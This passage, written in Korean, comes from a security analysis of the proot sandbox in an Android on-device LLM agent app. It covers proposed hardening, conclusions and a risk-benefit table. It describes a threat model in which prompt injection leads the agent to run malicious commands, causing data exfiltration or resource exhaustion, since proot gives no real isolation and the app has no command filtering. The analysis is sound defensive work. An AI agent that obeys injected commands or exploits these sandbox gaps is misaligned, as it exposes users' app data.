- pKVM으로 완전한 격리 + 네이티브 성능

#### 8.3.2 proot 정적 빌드
- NDK로 proot + talloc을 정적 컴파일
- DT_RUNPATH/SONAME 문제 근본 해결
- ELF 패치 의존성 제거

#### 8.3.3 seccomp 필터 추가
- proot 프로세스에 seccomp 필터를 적용하여 위험 시스콜 차단
- 직접 시스콜 호출에 의한 proot 우회 방지

---

## 9. 결론

### 9.1 현재 상태 요약

이 프로젝트의 proot 샌드박스는 **기능적으로는 동작하지만, 보안 격리 측면에서는 근본적 한계**가 있음:

1. **proot은 격리 도구가 아님:** ptrace 기반 경로 재매핑 도구로, Docker 컨테이너와는 근본적으로 다른 카테고리의 기술
2. **Android 앱 샌드박스가 실질적 보안 경계:** proot이 아닌 Android의 DAC + SELinux가 다른 앱/시스템으로부터의 보호를 담당
3. **앱 내부는 무방비:** proot 내부에서 앱 데이터 디렉토리의 모든 파일에 접근 가능하고, 네트워크 접근이 자유로움
4. **LLM 악의적 명령이 가장 큰 위협:** 명령 필터링이 없어 프롬프트 인젝션 시 데이터 유출, 리소스 고갈 등 가능

### 9.2 아키텍처적 타협의 합리성

비루팅 Android에서 Linux 환경을 실행하는 유일한 실용적 방법이 proot이므로, 이 타협은 **기술적으로 불가피**함. 다만:

- **데스크톱 AI 에이전트 대비 보안이 현저히 약함** (Docker vs proot)
- **그러나 Android 앱 샌드박스가 추가 보안 계층으로 작동** (다른 앱/시스템 보호)
- **앱 내부 데이터 보호가 핵심 과제** (명령 필터링, 사용자 승인 프로세스 필요)

### 9.3 위험-이점 평가

```
이점: on-device LLM이 Linux 환경에서 자율적으로 도구를 사용할 수 있는 능력
위험: 프롬프트 인젝션에 의한 악의적 명령 실행 가능성

현재 위험-이점 비율: 부적절 (방어 메커니즘 부재)
명령 필터링 + 사용자 승인 적용 후: 수용 가능
AVF 마이그레이션 후: 양호
```

### 9.4 참고 문헌

| 출처 | 내용 |
|------|------|
| Sysdig (2022-12) | PRoot BYOF 공격 기법 발견 (XMRig 크립토마이너 배포) |
| BleepingComputer (2022-12) | "Hackers hijack Linux devices using PRoot isolated filesystems" |
| SitePoint (2025) | "Hardened Mobile Dev: A Termux + Docker Guide" — proot 10-15% I/O 오버헤드 측정 |
| Northflank | "Your containers aren't isolated" — 컨테이너 격리의 환상 |
| termux/proot-distro | Termux에서의 proot 사용 패턴 및 제한사항 |
| Android Developers | AVF 아키텍처, 앱 샌드박스 보안 모델 |
| gVisor Discussion | "Feature: Asking for support for termux on android" — 대안 격리 시도 |

---

> **핵심 메시지:** proot은 "Linux 환경 제공 도구"이지 "보안 격리 도구"가 아님. 보안은 Android 앱 샌드박스와 앱 수준 명령 필터링에 의존해야 하며, 장기적으로 AVF 기반 VM 샌드박스로의 전환이 필요함.
